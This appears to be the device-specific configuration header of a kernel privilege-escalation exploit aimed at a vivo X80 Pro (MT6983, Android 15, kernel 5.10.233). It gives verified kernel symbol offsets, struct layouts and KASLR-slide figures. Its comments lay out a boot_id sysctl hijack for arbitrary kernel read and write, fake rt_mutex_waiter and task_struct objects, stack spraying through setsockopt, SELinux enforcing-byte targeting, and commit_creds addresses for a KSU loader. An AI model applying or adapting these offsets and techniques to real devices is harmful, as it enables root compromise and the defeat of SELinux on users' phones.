#ifndef TARGET_H
#define TARGET_H

// vivo X80 Pro (V2186A / PD2186B, MT6983 / Dimensity 9000), vivo OriginOS, Android 15
// Kernel 5.10.233-android12-9-g207f104a9682-dirty, kimage base 0xffffffc008000000
// Firmware: PD2186B_A_15.3.19.1.W10 (security patch 2025-11-01)
// Value provenance:
//   [nm]    a15_boot/vmlinux + a15_boot/kallsyms.txt (boot.img -> Image -> vmlinux-to-elf)
//   [disasm] targeted capstone disasm on a15_boot/Image (this target)
//   [src]   android_16.0_kernel_MT6983T sources (struct layouts, cross-checked)
//   [audit] offsets re-verified on the X80 Pro vmlinux (see _analysis/*.py)

#define BUILD_VARIANT_LABEL "pd2186_gl_5_10_233"

// ===== Memory layout (VA_BITS=39, 4K pages) =====
#define KIMAGE_TEXT_BASE 0xffffffc008000000ULL
// DRAM base 0x40000000 confirmed by /proc/device-tree/memory/reg (size 0x40000000).
// Kernel physical load 0x40000000 confirmed on-device via /proc/iomem after
// root: `40000000-427affff : Kernel code`, `42ad0000-42f1ffff : Kernel data`
// (System RAM starts at 0x40000000; ramoops at 0x48090000). This matches
// vendor_boot header kernel_addr=0x40000000 and P0_PHYS_OFFSET.
#define P0_PAGE_OFFSET 0xffffff8000000000ULL
// MTK DRAM base 0x40000000 (not Qualcomm 0x80000000). kernel phys load
// 0x40000000 (confirmed from /proc/iomem).
#define P0_PHYS_OFFSET 0x40000000ULL
#define P0_KERNEL_PHYS_LOAD 0x40000000ULL
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffff9000000000ULL
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END 0xffffffc000000000ULL

// ===== Kernel symbols ===== [nm, image offsets]
#define INIT_TASK_OFF 0x2aec200ULL
#define INIT_CRED_OFF 0x2b010b0ULL
#define ROOT_TASK_GROUP_OFF 0x2d32140ULL

// Composite image-address macros used by sysctl.c (text_addr(INIT_CRED) etc.)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_CRED (KIMAGE_TEXT_BASE + INIT_CRED_OFF)
// NOTE: RSCAN_SKIP_FLAG deliberately NOT defined on MT6983T (no Honor hw_rscan
// antiroot); sysctl.c's rscan step is compiled out via #ifdef (patch round 2).

// selinux_state. MT6983T bool layout: source order is
//   [disabled?] enforcing checkreqprot initialized policycap[]
// CONFIG_SECURITY_SELINUX_DISABLE decides whether `disabled` occupies byte0.
// sel_write_enforce writes the enforcing byte via a runtime-filled pointer
// slot *(0xa5d0048) (statically NULL) -- resolve H1(+0)/H2(+1) at P3-B with
// the boot_id 16B read of selinux_state before any permissive write.
// H1: enforcing@+0 checkreqprot@+1 initialized@+2
// H2: disabled@+0 enforcing@+1 checkreqprot@+2 initialized@+3
#define SELINUX_ENFORCING_OFF 0x2ec6900ULL  // selinux_state base; byte offset via SELINUX_ENFORCE_BYTE_OFF
// Module signature gate: is_module_sig_enforced() compiles to `mov w0,wzr; ret`
// (P0 batch2 disasm) -- this kernel NEVER enforces module signatures and no
// `sig_enforce` variable exists. No flip stage needed (SW-4 resolved: skip).
#define SIG_ENFORCE_OFF 0ULL                // unused; FLIP_SIG default off

// ===== sysctl-route (boot_id ctl_table hijack -> 16B read / arb write) =====
// random_table @0x2c451d0. boot_id entry verified byte-exact (P0 batch5):
//   0xac452d0: name=0x0a3be193 "boot_id" | data=0x0aee5b75 sysctl_bootid
//   0xac452e0: maxlen=0 | mode=0x124 (0444) | child=0 | handler=0x09a33b30
//              = proc_do_uuid.cfi_jt
// Standard 5.10 ctl_table layout: name@0 data@8 maxlen@0x10 mode@0x14
// child@0x18 handler@0x20 (40B entry).
#define CTL_TABLE_NAME_FIELD_OFF 0x00
#define CTL_TABLE_DATA_FIELD_OFF 0x08
#define CTL_BOOTID_ENTRY_OFF 0x2c44f98ULL
#define CTL_BOOTID_DATA_OFF (CTL_BOOTID_ENTRY_OFF + CTL_TABLE_DATA_FIELD_OFF)
// HIJACK read-back expectation: on Honor the hijacked ctl.data points at the
// nf_loggers slot and pred_hijack expects &nfulnl_logger. On MT6983T the
// loggers slot 0xaae1620 is STATICALLY ZERO (runtime-filled by nfnetlink_log
// registration, P0 batch9) -- primary/fallback pair resolved in sysctl.c:
//   primary VALUE = &loggers[0][1] = loggers+8 (expects &nfulnl_logger)
//   fallback VALUE = &nfulnl_logger (expects its static qword content:
//   *nfulnl_logger = ip6_dst_gc.cfi_jt = 0xffffffc00a33358a, P0 batch12)
#define HIJACK_FALLBACK_READBACK_OFF 0x23362f3ULL // *nfulnl_logger static qword

// ===== KASLR slide leak (printk loggers + sysctl boot_id) ===== [nm]
#define SLIDE_NFULNL_LOGGER_OFF 0x2ae16e8ULL  // nfulnl_logger object
// Runtime /proc/net/netfilter/nf_log shows nfnetlink_log at loggers[2][1]
// (init_net binds pf 2 = IPv4 on this boot; loggers+0x28 = 0x2ae1638).
// The Neo7 target used loggers[0][1] (0x2ae1620); the kernel only checks
// that the stamped value is an image pointer, so pointing at the live pf2
// slot lets boot_id read back the registered &nfulnl_logger. HIJACK_PAIR=1
// still falls back to &nfulnl_logger (readback = *nfulnl_logger = 0x23362f3).
#define SLIDE_LOGGERS_0_1_OFF 0x2ae1630ULL    // loggers[2][0]; sysctl.c adds +8 => loggers[2][1]
// sysctl_bootid is a 16-byte buffer at odd 0x...d8d; the aligned 64-bit
// rb_erase store targets buffer+3 (bytes 3..10) -- same trick as Honor.
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x2ee5d90ULL // sysctl_bootid+3
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_SYSCTL_BOOTID_OFF 0x2ee5d8dULL
// Stamped into fake_task->sched_class to armor the rt_mutex_setprio tail
// (P0 batch11: str x8,[x20,#0x98] with x8=rt_sched_class).
#define SLIDE_RT_SCHED_CLASS_OFF 0x25d0bc0ULL

#define SLIDE_NFULNL_LOGGER_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)
#define SLIDE_RT_SCHED_CLASS_IMAGE \
  (KIMAGE_TEXT_BASE + SLIDE_RT_SCHED_CLASS_OFF)

// pselect carrier is the MT6983T primary (no mcast geometry calibration yet);
// pselect shift calibrated at P3-C (H80GT default -2 as starting guess).
// 2026-09-22 P3-E mcast switch (static disasm of this vmlinux + local
// source cross-check). Carrier = TCP6 socket (AF_INET6/SOCK_STREAM,
// unconnected): tcp_v6_init_sock sets icsk_af_ops=ipv6_specific.
// setsockopt(IPPROTO_IPV6, 44, gsr, 264) chain and frames:
//   __arm64_sys_setsockopt 0x10 / __sys_setsockopt 0x80 /
//   sock_common_setsockopt (inet6_stream_ops) 0x40 /
//   tcp_setsockopt (tcpv6_prot.setsockopt) 0x40 /
//   ipv6_setsockopt (ipv6_specific.setsockopt) 0x40 /
//   do_ipv6_setsockopt 0x60 push + 0x270 local
// gsr copy at do_ipv6 local sp+0x158, size 0x104 (= group_source_req
// 4+128+128), SHARED by the MCAST guard cascade (opt 42..47), copied
// BEFORE family validation (zeroed head fails clean, plant stays).
// X80 Pro (PD2186B) vmlinux re-check (2026-12-22):
//   futex chain: el0_svc 0x10 + el0_svc_common 0x50 + __arm64_sys_futex 0xe0
//     + do_futex 0xc0 + futex_wait_requeue_pi 0x1b0 = 0x3b0 -> local sp = S-0x3b0.
//     rt_waiter is passed at sp+0x20 (rt_mutex_wait_proxy_lock / cleanup call
//     sites 0x82d3094/0x82d30e8: `add x2, sp, #0x20` / `add x1, sp, #0x20`),
//     so ghost waiter word0 = S-0x390.
//   TCP6 MCAST chain: el0_svc 0x10 + el0_svc_common 0x50 + __arm64_sys_setsockopt
//     0x10 + __sys_setsockopt 0x80 + sock_common_setsockopt 0x40 + tcp_setsockopt
//     0x40 + ipv6_setsockopt 0x40 + do_ipv6_setsockopt (push 0x60 + local 0x270)
//     = 0x480 -> local sp = S-0x480; 64-bit gsr copy at sp+0x48 => gsr base
//     = S-0x438 (opt 43/44/46/47 share the copy block; 42/45 branch to a
//     different handler at 0x96341c0, verified by jump table).
//   shift = (0x438-0x390)/8 = 21. Ghost words 0..9 map to gsr words 21..30,
//   inside the 33-word (0x108) copy => ALL ten waiter words user-controlled.
//   (Neo7 note: its static sum predicted 7 but device measured 21; here the
//    static geometry already yields 21 because of the deeper futex frame.
//    Keep SLIDE_MCAST_SHIFT / SLIDE_MCAST_OPT / SLIDE_MCAST_GAP_US /
//    SLIDE_MCAST_ROUNDS overridable at runtime for a DIAG re-calibration if
//    the device disagrees with this static derivation.)
#define SLIDE_CARRIER_MCAST 1
#define SLIDE_MCAST_SHIFT_BASE 21
// 5.10.233 X80 Pro: opt 43/44/46/47 share the 0x108 copy block at sp+0x48
// (jump table @0xa40abfc); 44 is the H80GT 5.10.236-family default.
#define SLIDE_MCAST_OPT_DEFAULT 44

// ===== struct rt_mutex_waiter — 5.10 classic layout =====
// (audit offsets.h: task_blocks_on_rt_mutex stp x20,x19,[x22,#0x30])
#define WAITER_TASK_OFF 0x30
#define WAITER_LOCK_OFF 0x38
#define WAITER_PRIO_OFF 0x40
#define WAITER_DEADLINE_OFF 0x48

#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x18
#define FAKE_WAITER_PI_TREE_PRIO_OFF WAITER_PRIO_OFF
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF WAITER_DEADLINE_OFF
#define FAKE_WAITER_TASK_OFF WAITER_TASK_OFF
#define FAKE_WAITER_LOCK_OFF WAITER_LOCK_OFF

// ===== struct task_struct (5.10.233 MT6983T) =====
//   usage 0x40 (audit: adjust_pi get_task_struct ldxr [task+0x40])
//   prio 0x84 / sched_class 0x98 (P0 batch11 rt_mutex_setprio stores)
//   pi_lock 0x86c pi_waiters 0x880 pi_top_task 0x890 pi_blocked_on 0x898
//           (audit offsets.h round-2/9 disasm cross-check)
//   real_cred 0x778 cred 0x780 comm 0x790 (audit offsets.h, commit_creds)
#define FAKE_TASK_USAGE_OFF 0x40
#define FAKE_TASK_PRIO_OFF 0x84
#define FAKE_TASK_NORMAL_PRIO_OFF 0x8c
#define FAKE_TASK_SCHED_CLASS_OFF 0x98
#define FAKE_TASK_PI_LOCK_OFF 0x86c
#define FAKE_TASK_PI_WAITERS_OFF 0x880
#define FAKE_TASK_PI_TOP_TASK_OFF 0x890
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x898

// ===== mm_struct =====
// mm->owner: mm_update_next_owner str xzr/x24,[x19,#0x348] (P0 batch7).
#define MM_OWNER_OFF 0x348
// sizeof(mm_struct)=0x3c0 (audit: mm_init movz w1,#0x3c0); consumed via
// common.h MM_STRUCT_SZ guard -> 0x3c0 here; KernelSnitch stride 0x3c0/order 3.

// ===== task_struct runtime fields =====
#define TASK_CRED_OFF 0x780
#define TASK_COMM_OFF 0x790

// ===== KSU loader link addresses (runtime = link + slide; P5) =====
#define LINK_COMMIT_CRED_ADDR 0xffffffc0081b1a5c
#define LINK_BOOTID_CTL_ADDR 0xffffffc00ac44f98
#define LINK_BOOTID_BUF_ADDR 0xffffffc00aee5d8d

// ===== Perf/KASLR probe notes (X80 Pro, measured 2026-12-22) =====
// SW_CPU_CLOCK samples hit 0xffffffd62be1ec48 (= __arch_clear_user, link
// 0xffffffc00801ec48) => slide 0x1623e00000, base 0xffffffd62be00000 on this
// boot. perf event_paranoid=-1 allows exclude_user kernel-IP sampling; HW
// counters work only for the first few opens (vendor perf-hal contention).

#endif
